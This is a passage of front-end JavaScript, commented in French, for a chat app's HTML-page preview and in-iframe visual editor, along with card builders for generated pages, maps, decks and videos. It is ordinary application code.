    if (!/<!doctype\s+html\b/i.test(doc)) {
        doc = `<!DOCTYPE html>\n${doc}`;
    }

    if (!/<head\b/i.test(doc)) {
        doc = doc.replace(/<html\b([^>]*)>/i, `<html$1><head>${HTML_PREVIEW_CSP}${baseHead}${HTML_PREVIEW_GUARD_STYLE}</head>`);
    } else {
        if (!/<meta[^>]+charset\s*=\s*["']?utf-8["']?/i.test(doc)) {
            doc = doc.replace(/<head\b[^>]*>/i, '$&<meta charset="UTF-8">');
        }
        if (!/<meta[^>]+name\s*=\s*["']viewport["']/i.test(doc)) {
            doc = doc.replace(/<head\b[^>]*>/i, '$&<meta name="viewport" content="width=device-width, initial-scale=1.0">');
        }
        if (!/id=(["'])myllm-preview-guard\1/i.test(doc)) {
            doc = doc.replace(/<head\b[^>]*>/i, `$&${HTML_PREVIEW_GUARD_STYLE}`);
        }
        // Injectée en dernier → se retrouve juste après <head> (gouverne tout ce qui suit).
        if (!/http-equiv\s*=\s*["']content-security-policy["']/i.test(doc)) {
            doc = doc.replace(/<head\b[^>]*>/i, `$&${HTML_PREVIEW_CSP}`);
        }
    }

    if (!/<body\b/i.test(doc)) {
        if (/<\/head>/i.test(doc)) {
            doc = doc.replace(/<\/head>/i, '</head><body>');
        }
        if (!/<\/body>/i.test(doc)) {
            doc += '</body>';
        }
    }

    if (!/<\/html>/i.test(doc)) {
        doc += '</html>';
    }

    return doc;
}

// Tout document HTML chargé via blob: (aperçu ET nouvel onglet) a pour base l'URL blob:
// (origine opaque) : un chemin absolu /assets/img/generated/… n'y résout PAS vers l'origine
// de l'app → blob: invalide → image cassée. On réécrit donc les images générées par MIA en
// URL absolue (servies statiquement par l'app, sans auth). Le HTML stocké/téléchargé reste
// inchangé (download = images ré-embarquées en data-URI côté serveur).
function absolutizeGeneratedAssets(html) {
    return String(html || '').replace(
        /(\s(?:src|srcset)\s*=\s*["'])\/assets\/img\/generated\//gi,
        '$1' + location.origin + '/assets/img/generated/'
    );
}

// Inverse d'absolutize AVANT persistance : retire l'origine absolue ET la query
// de signature (?e=&s=, cf. MediaUrl côté serveur). Un aperçu blob: charge des
// URL signées expirantes ; les stocker figerait une signature morte dans le
// contenu — au prochain rendu, signHtmlAssets ne re-signerait pas un chemin déjà
// « queried » (garde d'idempotence) et l'image casserait passé le TTL. Le `&`
// d'une URL signée est sérialisé en `&amp;` par le DOM de l'éditeur : les deux
// formes sont tolérées. Le contenu stocké reste des chemins relatifs canoniques.
function relativizeGeneratedAssets(html) {
    return String(html || '')
        .split(location.origin + '/assets/img/generated/').join('/assets/img/generated/')
        .replace(
            /(\/assets\/(?:img|video)\/generated\/[A-Za-z0-9._-]+)\?e=\d+&(?:amp;)?s=[a-f0-9]+/gi,
            '$1'
        );
}

// =========================================================
// ÉDITEUR VISUEL DE L'APERÇU (mode « Éditer »)
// =========================================================
// Marque les <style>/<script>/<link> D'ORIGINE de la page. À la sauvegarde, l'éditeur
// ne conserve que ceux-là : les feuilles injectées au RUNTIME (ex. Tailwind Play CDN
// génère un <style> au chargement) seraient sinon dupliquées à chaque cycle d'édition.
// DOMParser est inerte (aucun script exécuté, pas d'injection pendant le parse).
function annotateOriginalAssets(html) {
    try {
        const doc = new DOMParser().parseFromString(html, 'text/html');
        doc.querySelectorAll('style, script, link').forEach((n) => n.setAttribute('data-mia-keep', ''));
        return '<!DOCTYPE html>\n' + doc.documentElement.outerHTML;
    } catch (_) {
        return html;
    }
}

// Code exécuté DANS l'iframe d'aperçu (sérialisé via toString puis injecté en <script>
// inline — autorisé par la CSP). Il ne doit référencer AUCUNE variable de chat.js.
// Dialogue avec le parent par postMessage (origine opaque → targetOrigin '*', aucun
// secret ne transite). La sandbox n'a pas allow-modals : prompt() est inerte, la saisie
// d'URL de lien se fait donc dans un mini-champ du menu flottant.
function miaPreviewEditor() {
    'use strict';
    var SEL = 'p,h1,h2,h3,h4,h5,h6,li,td,th,blockquote,figcaption,label,dt,dd,a,button,strong,em,b,i,small,cite,q,span,img';
    var editOn = false;
    var selected = null;
    var hovered = null;
    var saveTimer = null;
    var menu = null;
    var urlRow = null;
    var urlInput = null;

    function post(msg) { try { window.parent.postMessage(msg, '*'); } catch (e) {} }

    // Reconstruit le HTML « propre » : sans l'outillage éditeur/aperçu, sans les
    // styles/scripts injectés au runtime, sans les attributs d'état d'édition.
    function serialize() {
        var root = document.documentElement.cloneNode(true);
        root.querySelectorAll('[data-mia-editor]').forEach(function (n) { n.remove(); });
        root.querySelectorAll('style:not([data-mia-keep]), script:not([data-mia-keep]), link:not([data-mia-keep])')
            .forEach(function (n) { n.remove(); });
        root.querySelectorAll('[data-mia-keep]').forEach(function (n) { n.removeAttribute('data-mia-keep'); });
        root.querySelectorAll('[contenteditable]').forEach(function (n) { n.removeAttribute('contenteditable'); });
        root.querySelectorAll('.mia-edit-hover, .mia-edit-selected').forEach(function (n) {
            n.classList.remove('mia-edit-hover');
            n.classList.remove('mia-edit-selected');
            if (!n.getAttribute('class')) n.removeAttribute('class');
        });
        return '<!DOCTYPE html>\n' + root.outerHTML;
    }

    function scheduleSave() {
        clearTimeout(saveTimer);
        saveTimer = setTimeout(function () {
            post({ type: 'mia-html-changed', html: serialize() });
        }, 800);
    }

    function makeBtn(label, title, extraClass, onClick) {
        var b = document.createElement('button');
        b.type = 'button';
        b.className = 'mia-btn' + (extraClass ? ' ' + extraClass : '');
        b.textContent = label;
        b.title = title;
        b.addEventListener('click', function (e) {
            e.preventDefault();
            e.stopPropagation();
            onClick();
        });
        return b;
    }

    // Applique une commande de mise en forme à la sélection courante ; si aucune
    // sélection dans l'élément, agit sur tout son contenu.
    function exec(cmd) {
        if (!selected || selected.tagName === 'IMG') return;
        var sel = document.getSelection();
        if (!sel || sel.isCollapsed || !selected.contains(sel.anchorNode)) {
            var r = document.createRange();
            r.selectNodeContents(selected);
            sel.removeAllRanges();
            sel.addRange(r);
        }
        document.execCommand(cmd, false, null);
        scheduleSave();
    }

    function hideUrlRow() {
        if (urlRow) urlRow.classList.remove('open');
    }

    function toggleUrlRow() {
        if (!urlRow || !selected) return;
        if (urlRow.classList.contains('open')) { hideUrlRow(); return; }
        var link = selected.tagName === 'A' ? selected : selected.querySelector('a');
        urlInput.value = link ? (link.getAttribute('href') || '') : '';
        urlRow.classList.add('open');
        urlInput.focus();
    }

    function applyLink() {
        if (!selected) return;
        var url = (urlInput.value || '').trim();
        if (url === '') { hideUrlRow(); return; }
        if (!/^https?:\/\//i.test(url)) url = 'https://' + url;
        if (selected.tagName === 'A') {
            selected.setAttribute('href', url);
        } else {
            var sel = document.getSelection();
            if (!sel || sel.isCollapsed || !selected.contains(sel.anchorNode)) {
                var r = document.createRange();
                r.selectNodeContents(selected);
                sel.removeAllRanges();
                sel.addRange(r);
            }
            document.execCommand('createLink', false, url);
        }
        hideUrlRow();
        scheduleSave();
    }

    function buildMenu() {
        menu = document.createElement('div');
        menu.id = 'mia-editor-menu';
        menu.setAttribute('data-mia-editor', '');
        // preventDefault sur mousedown : conserve la sélection de texte quand on
        // clique un bouton (sauf sur le champ URL, qui doit prendre le focus).
        menu.addEventListener('mousedown', function (e) {
            if (e.target.tagName !== 'INPUT') e.preventDefault();
            e.stopPropagation();
        });

        var row = document.createElement('div');
        row.className = 'mia-row';
        var bBold = makeBtn('B', t('Gras'), 'mia-text-only', function () { exec('bold'); });
        bBold.style.fontWeight = '700';
        var bItalic = makeBtn('I', t('Italique'), 'mia-text-only', function () { exec('italic'); });
        bItalic.style.fontStyle = 'italic';
        row.appendChild(bBold);
        row.appendChild(bItalic);
        row.appendChild(makeBtn('Normal', t('Retirer la mise en forme'), 'mia-text-only', function () { exec('removeFormat'); }));
        row.appendChild(makeBtn('🔗', t('Lien hypertexte'), 'mia-text-only', toggleUrlRow));
        row.appendChild(makeBtn('🖼️', t('Insérer une image après cet élément'), 'mia-text-only', function () {
            post({ type: 'mia-request-image', mode: 'insert' });
        }));
        row.appendChild(makeBtn('Remplacer', t('Remplacer cette image'), 'mia-img-only', function () {
            post({ type: 'mia-request-image', mode: 'replace' });
        }));
        row.appendChild(makeBtn(t('Supprimer'), t('Supprimer cette image'), 'mia-img-only', function () {
            if (selected && selected.tagName === 'IMG') {
                var img = selected;
                deselect(true);
                img.remove();
                scheduleSave();
            }
        }));
        menu.appendChild(row);

        urlRow = document.createElement('div');
        urlRow.className = 'mia-url-row';
        urlInput = document.createElement('input');
        urlInput.type = 'text';
        urlInput.placeholder = 'https://exemple.com';
        urlInput.addEventListener('keydown', function (e) {
            e.stopPropagation();
            if (e.key === 'Enter') { e.preventDefault(); applyLink(); }
            if (e.key === 'Escape') hideUrlRow();
        });
        urlRow.appendChild(urlInput);
        urlRow.appendChild(makeBtn('OK', t('Appliquer le lien'), '', applyLink));
        menu.appendChild(urlRow);

        document.body.appendChild(menu);
    }

    function placeMenu(el) {
        menu.style.display = 'block';
        var rect = el.getBoundingClientRect();
        var top = rect.top - menu.offsetHeight - 8;
        if (top < 4) top = Math.min(rect.bottom + 8, window.innerHeight - menu.offsetHeight - 4);
        var left = Math.max(4, Math.min(rect.left, window.innerWidth - menu.offsetWidth - 4));
        menu.style.top = Math.max(4, top) + 'px';
        menu.style.left = left + 'px';
    }

    function clearHover() {
        if (hovered) {
            hovered.classList.remove('mia-edit-hover');
            if (!hovered.getAttribute('class')) hovered.removeAttribute('class');
            hovered = null;
        }
    }

    function deselect(hideMenu) {
        if (selected) {
            selected.removeAttribute('contenteditable');
            selected.classList.remove('mia-edit-selected');
            if (!selected.getAttribute('class')) selected.removeAttribute('class');
            selected = null;
        }
        if (hideMenu && menu) { menu.style.display = 'none'; hideUrlRow(); }
    }

    function select(el) {
        deselect(false);
        clearHover();
        selected = el;
        el.classList.add('mia-edit-selected');
        var isImg = el.tagName === 'IMG';
        menu.querySelectorAll('.mia-text-only').forEach(function (b) { b.style.display = isImg ? 'none' : ''; });
        menu.querySelectorAll('.mia-img-only').forEach(function (b) { b.style.display = isImg ? '' : 'none'; });
        hideUrlRow();
        if (!isImg) {
            el.setAttribute('contenteditable', 'true');
            el.focus();
        }
        placeMenu(el);
    }

    function insertImage(url, mode) {
        if (mode === 'replace' && selected && selected.tagName === 'IMG') {
            selected.setAttribute('src', url);
            selected.removeAttribute('srcset');
        } else {
            var img = document.createElement('img');
            img.src = url;
            img.alt = '';
            img.style.maxWidth = '100%';
            if (selected) selected.insertAdjacentElement('afterend', img);
            else document.body.appendChild(img);
        }
        scheduleSave();
    }

    function setEditMode(on) {
        editOn = !!on;
        if (!editOn) {
            deselect(true);
            clearHover();
        }
        document.documentElement.classList.toggle('mia-editing', editOn);
    }

    function targetOf(e) {
        var cible = e.target;
        return (cible && cible.closest && !menu.contains(cible)) ? cible.closest(SEL) : null;
    }

    document.addEventListener('mouseover', function (e) {
        if (!editOn) return;
        var el = targetOf(e);
        if (hovered && hovered !== el) clearHover();
        if (el && el !== selected && el !== hovered) {
            hovered = el;
            el.classList.add('mia-edit-hover');
        }
    }, true);

    document.addEventListener('mouseout', function (e) {
        if (!editOn || !hovered) return;
        if (targetOf(e) === hovered && !hovered.contains(e.relatedTarget)) clearHover();
    }, true);

    // Capture : neutralise liens/boutons de la page en mode édition, sélectionne l'élément.
    document.addEventListener('click', function (e) {
        if (!editOn) return;
        if (menu.contains(e.target)) return;
        e.preventDefault();
        e.stopPropagation();
        var el = targetOf(e);
        if (!el) { deselect(true); return; }
        if (el !== selected) select(el);
        else placeMenu(el);
    }, true);

    document.addEventListener('submit', function (e) {
        if (editOn) { e.preventDefault(); e.stopPropagation(); }
    }, true);

    document.addEventListener('input', function () {
        if (editOn) scheduleSave();
    });

    window.addEventListener('scroll', function () {
        if (editOn && selected && menu && menu.style.display === 'block') placeMenu(selected);
    }, true);

    window.addEventListener('message', function (e) {
        var d = e && e.data ? e.data : {};
        if (d.type === 'mia-edit-mode') setEditMode(!!d.on);
        else if (d.type === 'mia-insert-image' && typeof d.url === 'string') insertImage(d.url, d.mode);
    });

    function init() {
        buildMenu();
        post({ type: 'mia-editor-ready' });
    }
    if (document.readyState === 'loading') document.addEventListener('DOMContentLoaded', init);
    else init();
}

const HTML_PREVIEW_EDITOR_STYLE = `<style data-mia-editor>
.mia-edit-hover { outline: 2px dashed #7c3aed !important; outline-offset: 2px; cursor: pointer; }
.mia-edit-selected { outline: 2px solid #7c3aed !important; outline-offset: 2px; }
html.mia-editing a { cursor: default; }
#mia-editor-menu { position: fixed; z-index: 2147483647; display: none; background: #1f2937; color: #f9fafb; border-radius: 8px; box-shadow: 0 4px 16px rgba(0,0,0,.35); padding: 4px; font: 13px/1.4 system-ui, sans-serif; }
#mia-editor-menu .mia-row { display: flex; gap: 2px; align-items: center; }
#mia-editor-menu .mia-btn { background: transparent; color: inherit; border: 0; border-radius: 5px; padding: 4px 8px; cursor: pointer; font: inherit; white-space: nowrap; }
#mia-editor-menu .mia-btn:hover { background: rgba(255,255,255,.14); }
#mia-editor-menu .mia-url-row { display: none; margin-top: 4px; gap: 2px; }
#mia-editor-menu .mia-url-row.open { display: flex; }
#mia-editor-menu .mia-url-row input { flex: 1; min-width: 220px; border: 0; border-radius: 5px; padding: 4px 6px; font: inherit; color: #111827; background: #f9fafb; }
</style>`;
const HTML_PREVIEW_EDITOR_SCRIPT = '<scr' + 'ipt data-mia-editor>(' + miaPreviewEditor.toString() + ')();</scr' + 'ipt>';

function buildHtmlPreviewDoc(html, editable) {
    let raw = cleanHtmlCode(String(html || ''));
    if (editable) raw = annotateOriginalAssets(raw);
    raw = absolutizeGeneratedAssets(raw);
    let doc = ensureHtmlPreviewGuards(raw);
    if (editable) {
        doc = doc.replace(/<\/body>/i, () => HTML_PREVIEW_EDITOR_STYLE + HTML_PREVIEW_EDITOR_SCRIPT + '</body>');
    }
    return doc;
}

/**
 * La conversation affichée contient-elle une page HTML générée ?
 * (mode itération : le serveur repart TOUJOURS de la dernière page —
 * GeneratedHtml::latestForConversation — dès qu'une page existe.)
 */
function conversationHasGeneratedHtml() {
    return !!document.querySelector('#chatMessages .message-assistant .btn-open-html-viewer');
}

/**
 * Aligne la pastille d'outil sur la conversation affichée (chargement de page,
 * changement de conversation). Deux sources, dans cet ordre :
 *   1. le choix mémorisé pour CETTE conversation — il fait foi, quel que soit
 *      le type d'outil ;
 *   2. à défaut seulement, le mode itération d'une page HTML : une
 *      conversation qui porte déjà une page générée arme l'outil Page HTML,
 *      même sans mémoire locale (conversation menée depuis un autre appareil).
 * Sans l'un ni l'autre, la pastille de la conversation précédente est retirée.
 */
function syncToolForConversation() {
    if (window.restoreToolForConversation?.()) return;
    if (conversationHasGeneratedHtml()) window.armToolFromPicker?.(['html', 'html_illustrated']);
    else window.clearSelectedTool?.();
}

function buildHtmlCard(msgId, htmlSize) {
    const sizeKo = (htmlSize / 1024).toFixed(1);
    return `<div class="msg-html-card">
        <div class="msg-html-card-icon">
            <svg width="20" height="20" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><circle cx="12" cy="12" r="10"/><line x1="2" y1="12" x2="22" y2="12"/><path d="M12 2a15.3 15.3 0 0 1 4 10 15.3 15.3 0 0 1-4 10 15.3 15.3 0 0 1-4-10 15.3 15.3 0 0 1 4-10z"/></svg>
        </div>
        <div class="msg-html-card-info">
            <span class="msg-html-card-name">page.html</span>
            <span style="color:var(--text-muted);font-size:11px">${sizeKo} Ko</span>
        </div>
        <div class="msg-html-card-actions">
            <button class="btn-open-html-viewer btn-secondary" data-msg-id="${msgId || ''}" style="font-size:12px;padding:4px 10px">
                <svg width="12" height="12" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" style="margin-right:3px"><rect x="2" y="3" width="20" height="14" rx="2"/><line x1="8" y1="21" x2="16" y2="21"/><line x1="12" y1="17" x2="12" y2="21"/></svg>Ouvrir
            </button>
            <button class="btn-download-html btn-secondary" data-msg-id="${msgId || ''}" style="font-size:12px;padding:4px 10px">
                <svg width="12" height="12" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" style="margin-right:3px"><path d="M21 15v4a2 2 0 0 1-2 2H5a2 2 0 0 1-2-2v-4"/><polyline points="7 10 12 15 17 10"/><line x1="12" y1="15" x2="12" y2="3"/></svg>Télécharger
            </button>
            <button class="btn-open-html-external btn-secondary" data-msg-id="${msgId || ''}" style="font-size:12px;padding:4px 10px">
                <svg width="12" height="12" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" style="margin-right:3px"><path d="M18 13v6a2 2 0 0 1-2 2H5a2 2 0 0 1-2-2V8a2 2 0 0 1 2-2h6"/><polyline points="15 3 21 3 21 9"/><line x1="10" y1="14" x2="21" y2="3"/></svg>Fenêtre
            </button>
            ${buildShareCreationBtn(msgId)}
        </div>
    </div>`;
}

// Icône + bouton « Partager » des cartes de créations (lien unique /share/{token}).
const SHARE_CREATION_SVG = '<svg width="12" height="12" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" style="margin-right:3px"><circle cx="18" cy="5" r="3"/><circle cx="6" cy="12" r="3"/><circle cx="18" cy="19" r="3"/><line x1="8.59" y1="13.51" x2="15.42" y2="17.49"/><line x1="15.41" y1="6.51" x2="8.59" y2="10.49"/></svg>';

function buildShareCreationBtn(msgId, token) {
    const jeton = token || '';
    return `<button class="btn-share-creation btn-secondary${jeton ? ' shared' : ''}" data-msg-id="${msgId || ''}" data-share-token="${escHtml(jeton)}"
        title="${escHtml(t('Partager par lien (visible uniquement par les utilisateurs connectés)'))}" style="font-size:12px;padding:4px 10px">${SHARE_CREATION_SVG}${escHtml(jeton ? t('Partagé') : t('Partager'))}</button>`;
}

function buildMapCard(msgId, spec) {
    const title = escHtml((spec && spec.title) || t('Itinéraire'));
    const steps = (spec && Array.isArray(spec.waypoints)) ? spec.waypoints.length : 0;
    return `<div class="msg-html-card msg-map-card">
        <div class="msg-html-card-icon">
            <svg width="20" height="20" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><polygon points="1 6 8 3 16 6 23 3 23 18 16 21 8 18 1 21"/><line x1="8" y1="3" x2="8" y2="18"/><line x1="16" y1="6" x2="16" y2="21"/></svg>
        </div>
        <div class="msg-html-card-info">
            <span class="msg-html-card-name">🗺 ${title}</span>
            <span style="color:var(--text-muted);font-size:11px">${steps} étape${steps > 1 ? 's' : ''}</span>
        </div>
        <div class="msg-html-card-actions">
            <button class="btn-open-map-viewer btn-secondary" data-msg-id="${msgId || ''}" style="font-size:12px;padding:4px 10px">
                <svg width="12" height="12" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" style="margin-right:3px"><rect x="2" y="3" width="20" height="14" rx="2"/><line x1="8" y1="21" x2="16" y2="21"/><line x1="12" y1="17" x2="12" y2="21"/></svg>Ouvrir la carte
            </button>
            ${buildShareCreationBtn(msgId)}
        </div>
    </div>`;
}

/** Carte de création d'une présentation (parité avec le rendu serveur message.php). */
function buildDeckCard(msgId, spec) {
    const title = escHtml((spec && spec.title) || t('Présentation'));
    const count = (spec && Array.isArray(spec.slides)) ? spec.slides.length : 0;
    return `<div class="msg-html-card msg-deck-card">
        <div class="msg-html-card-icon">
            <svg width="20" height="20" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><rect x="2" y="3" width="20" height="13" rx="2"/><path d="M8 21h8M12 16v5"/></svg>
        </div>
        <div class="msg-html-card-info">
            <span class="msg-html-card-name">📊 ${title}</span>
            <span style="color:var(--text-muted);font-size:11px">${count} slide${count > 1 ? 's' : ''}</span>
        </div>
        <div class="msg-html-card-actions">
            <button class="btn-open-deck btn-secondary" data-msg-id="${msgId || ''}" style="font-size:12px;padding:4px 10px">
                <svg width="12" height="12" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" style="margin-right:3px"><rect x="2" y="3" width="20" height="14" rx="2"/><line x1="8" y1="21" x2="16" y2="21"/><line x1="12" y1="17" x2="12" y2="21"/></svg>Ouvrir
            </button>
            ${buildShareCreationBtn(msgId)}
        </div>
    </div>`;
}

function buildVideoMetaText(meta) {
    if (!meta) return '';
    const parts = [];
    if (meta.model) parts.push(meta.model);
    if (meta.seconds) parts.push(`${meta.seconds}s`);
    if (meta.size) parts.push(meta.size);
    if (meta.format) parts.push(String(meta.format).toUpperCase());
    return parts.join(' · ');
}

function buildVideoCard(msgId, videoUrl, metaText, filename) {
    const safeName = escHtml(filename || 'video.mp4');
    return `<div class="msg-video-card">
        <div class="msg-video-card-icon">
            <svg width="20" height="20" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><rect x="2" y="4" width="20" height="16" rx="2"/><polygon points="10 9 16 12 10 15"/></svg>
        </div>
        <div class="msg-video-card-info">
            <span class="msg-video-card-name">${safeName}</span>
            <span style="color:var(--text-muted);font-size:11px">${escHtml(metaText || t('Vidéo MP4'))}</span>
        </div>
        <div class="msg-video-card-actions">
            <button class="btn-open-video-viewer btn-secondary" data-msg-id="${msgId || ''}" data-video-url="${escHtml(videoUrl || '')}" data-filename="${safeName}" style="font-size:12px;padding:4px 10px">
                <svg width="12" height="12" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" style="margin-right:3px"><rect x="2" y="4" width="20" height="16" rx="2"/><polygon points="10 9 16 12 10 15"/></svg>Ouvrir
            </button>
            <button class="btn-download-video btn-secondary" data-msg-id="${msgId || ''}" data-video-url="${escHtml(videoUrl || '')}" data-filename="${safeName}" style="font-size:12px;padding:4px 10px">
                <svg width="12" height="12" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" style="margin-right:3px"><path d="M21 15v4a2 2 0 0 1-2 2H5a2 2 0 0 1-2-2v-4"/><polyline points="7 10 12 15 17 10"/><line x1="12" y1="15" x2="12" y2="3"/></svg>Télécharger
            </button>
            ${buildShareCreationBtn(msgId)}
        </div>
    </div>`;
}

// =========================================================
// VIEWER HTML
// =========================================================
function setViewerLayoutState() {
    const htmlOpen = document.getElementById('htmlViewer')?.classList.contains('open');
    const videoOpen = document.getElementById('videoViewer')?.classList.contains('open');
    const mapOpen = document.getElementById('mapViewer')?.classList.contains('open');
    const deckOpen = document.getElementById('deckViewer')?.classList.contains('open');
    const tablesOpen = document.getElementById('tablesViewer')?.classList.contains('open');
    document.querySelector('.app')?.classList.toggle('viewer-open', !!(htmlOpen || videoOpen || mapOpen || deckOpen || tablesOpen));
}

/** Ferme le volet présentation (deck.js peut ne pas être chargé). */
function closeDeckViewer() {
    if (window.Deck?.close) window.Deck.close();
}

/** Ferme le volet des tables de travail (work-tables.js peut ne pas être chargé). */
function closeTablesViewer() {
    if (window.MiaTables?.close) window.MiaTables.close();
}

function openHtmlViewer(html, msgId, loading) {
    const viewer = document.getElementById('htmlViewer');
    if (!viewer) return;
    closeVideoViewer();
    closeMapViewer();
    closeDeckViewer();
    closeTablesViewer();
    viewer.classList.add('open');
    setPreviewDevice('desktop'); // repart toujours en desktop à l'ouverture
    setViewerLayoutState();

    document.getElementById('htmlViewerLoading').style.display = loading ? '' : 'none';
    document.getElementById('htmlViewerCode').style.display    = 'none';
    document.getElementById('htmlViewerFrame').style.display   = 'none';
    setHtmlEditMode(false);
    if (loading) {
        const editBtn = document.getElementById('htmlViewerEdit');
        if (editBtn) editBtn.style.display = 'none';
    }

    if (!loading && html) {
        currentHtmlContent = html;
        currentHtmlMsgId   = msgId;
        switchToHtmlPreview(html);
    }
}

function closeHtmlViewer() {
    setHtmlEditMode(false);
    closeHtmlImagePicker();
    document.getElementById('htmlViewer')?.classList.remove('open');
    const frame = document.getElementById('htmlViewerFrame');
    if (frame) {
        frame.removeAttribute('srcdoc');
        frame.removeAttribute('src');
    }
    if (currentHtmlPreviewUrl) {
        URL.revokeObjectURL(currentHtmlPreviewUrl);
        currentHtmlPreviewUrl = null;
    }
    setViewerLayoutState();
}

function showHtmlViewerCode(html) {
    document.getElementById('htmlViewerLoading').style.display = 'none';
    const codeDiv = document.getElementById('htmlViewerCode');
    const pre     = document.getElementById('htmlViewerCodePre');
    if (codeDiv) codeDiv.style.display = '';
    if (pre)     pre.textContent = html || '';
    document.getElementById('htmlViewerFrame').style.display = 'none';
    setHtmlTab('code');
}

function switchToHtmlPreview(html) {
    document.getElementById('htmlViewerLoading').style.display = 'none';
    document.getElementById('htmlViewerCode').style.display    = 'none';
    const frame = document.getElementById('htmlViewerFrame');
    if (!frame) return;
    frame.style.display = '';
    // L'éditeur n'est injecté que pour une page persistée (msgId connu → sauvegarde possible).
    const editBtn = document.getElementById('htmlViewerEdit');
    if (editBtn) editBtn.style.display = currentHtmlMsgId ? '' : 'none';
    const previewDoc = buildHtmlPreviewDoc(html, !!currentHtmlMsgId);

    // Utilise un blob URL (même approche que l'onglet externe) pour éviter
    // les cas où srcdoc reste vide selon la structure HTML générée.
    if (currentHtmlPreviewUrl) {
        URL.revokeObjectURL(currentHtmlPreviewUrl);
        currentHtmlPreviewUrl = null;
    }
    const blob = new Blob([previewDoc], { type: 'text/html;charset=utf-8' });
    currentHtmlPreviewUrl = URL.createObjectURL(blob);
    frame.removeAttribute('srcdoc');
    frame.src = currentHtmlPreviewUrl;
    setHtmlTab('preview');
}

function setHtmlTab(tab) {
    document.getElementById('htmlTabCode')?.classList.toggle('active',    tab === 'code');
    document.getElementById('htmlTabPreview')?.classList.toggle('active', tab === 'preview');
}

// Recharge l'aperçu (rejoue le JS / les animations de la page).
function refreshHtmlPreview() {
    if (currentHtmlContent) switchToHtmlPreview(currentHtmlContent);
}

// =========================================================
// MODE ÉDITION DE L'APERÇU (côté parent)
// =========================================================
function setHtmlEditMode(on) {
    htmlEditMode = !!on;
    document.getElementById('htmlViewerEdit')?.classList.toggle('edit-active', htmlEditMode);
    if (!htmlEditMode) {
        closeHtmlImagePicker();
        setHtmlSaveState(null);
    }
    postToHtmlPreview({ type: 'mia-edit-mode', on: htmlEditMode });
}

function postToHtmlPreview(msg) {
    const frame = document.getElementById('htmlViewerFrame');
    try { frame?.contentWindow?.postMessage(msg, '*'); } catch (_) {}
}

// Indicateur de sauvegarde dans la barre du viewer : saving | saved | error | null.
function setHtmlSaveState(state) {
    const el = document.getElementById('htmlViewerSaveState');
    if (!el) return;
    clearTimeout(htmlSaveStateTimer);
    el.classList.remove('saving', 'saved', 'error');
    if (!state) { el.style.display = 'none'; el.textContent = ''; return; }
    el.style.display = '';
    el.classList.add(state);
    el.textContent = state === 'saving' ? 'Enregistrement…'
                   : state === 'saved'  ? t('Enregistré ✓')
                   : t('Échec de l\'enregistrement');
    if (state === 'saved') {
        htmlSaveStateTimer = setTimeout(() => setHtmlSaveState(null), 2500);
    }
}

// Sauvegarde le HTML renvoyé par l'éditeur de l'iframe (débounce déjà fait côté iframe).
// Les URL d'images générées, absolutisées pour l'affichage blob:, sont re-relativisées
// avant persistance (le HTML stocké reste portable, cf. absolutizeGeneratedAssets).
async function saveEditedHtml(html) {
    if (!currentHtmlMsgId) return;
    const rel = relativizeGeneratedAssets(html);
    currentHtmlContent = rel; // Code / Télécharger / Fenêtre servent la version éditée
    setHtmlSaveState('saving');
    try {
        const res = await fetch(`/chat/message/${currentHtmlMsgId}/html`, {
            method: 'POST',
            headers: { 'X-CSRF-Token': csrfToken, 'Content-Type': 'application/json' },
            body: JSON.stringify({ html: rel }),
        });
        const data = await res.json().catch(() => ({}));
        if (!res.ok || !data.ok) throw new Error(data.error || 'save');
        setHtmlSaveState('saved');
    } catch (_) {
        setHtmlSaveState('error');
    }
}

// Petit panneau fichier/URL affiché quand l'éditeur demande une image.
function openHtmlImagePicker(mode) {
    htmlImagePickerMode = mode === 'replace' ? 'replace' : 'insert';
    const picker = document.getElementById('htmlImagePicker');
    if (!picker) return;
    const urlInput = document.getElementById('htmlImagePickerUrl');
    if (urlInput) urlInput.value = '';
    const title = document.getElementById('htmlImagePickerTitle');
    if (title) title.textContent = htmlImagePickerMode === 'replace' ? 'Remplacer l\'image' : t('Insérer une image');
    picker.style.display = '';
}

function closeHtmlImagePicker() {
    const picker = document.getElementById('htmlImagePicker');
    if (picker) picker.style.display = 'none';
}

// Transmet l'URL choisie à l'éditeur de l'iframe. Les chemins relatifs de l'app sont
// absolutisés (contexte blob: — même besoin que absolutizeGeneratedAssets).
function sendImageToHtmlPreview(url) {
    const abs = /^https?:\/\//i.test(url) ? url : location.origin + url;
    postToHtmlPreview({ type: 'mia-insert-image', url: abs, mode: htmlImagePickerMode });
    closeHtmlImagePicker();
}

async function uploadHtmlPickedImage(file) {
    if (!file || !currentHtmlMsgId) return;
    const fd = new FormData();
    fd.append('image', file);
    setHtmlSaveState('saving');
    try {
        const res = await fetch(`/chat/message/${currentHtmlMsgId}/html-image`, {
            method: 'POST',
            headers: { 'X-CSRF-Token': csrfToken },
            body: fd,
        });
        const data = await res.json().catch(() => ({}));
        if (!res.ok || !data.ok || !data.url) throw new Error(data.error || 'upload');
        setHtmlSaveState(null);
        sendImageToHtmlPreview(data.url);
    } catch (err) {
        setHtmlSaveState(null);
        showToast(err && err.message && err.message !== 'upload' ? err.message : t('Échec de l\'envoi de l\'image.'), 'error');
    }
}

// Bascule l'aperçu entre rendu pleine largeur (desktop) et gabarit téléphone (390px centré).
function setPreviewDevice(mode) {
    const viewer = document.getElementById('htmlViewer');
    if (!viewer) return;
    const mobile = mode === 'mobile';
    viewer.classList.toggle('preview-mobile', mobile);
    document.getElementById('htmlDeviceDesktop')?.classList.toggle('active', !mobile);
    document.getElementById('htmlDeviceMobile')?.classList.toggle('active', mobile);
}

// Largeur du panneau pilotée par --viewer-width (le panneau ET le décalage du chat la lisent).
// `px` et les bornes sont en pixels de PAGE : la taille d'affichage zoome <html>,
// la largeur de la fenêtre est donc ramenée à l'échelle de la page.
function applyViewerWidth(px) {
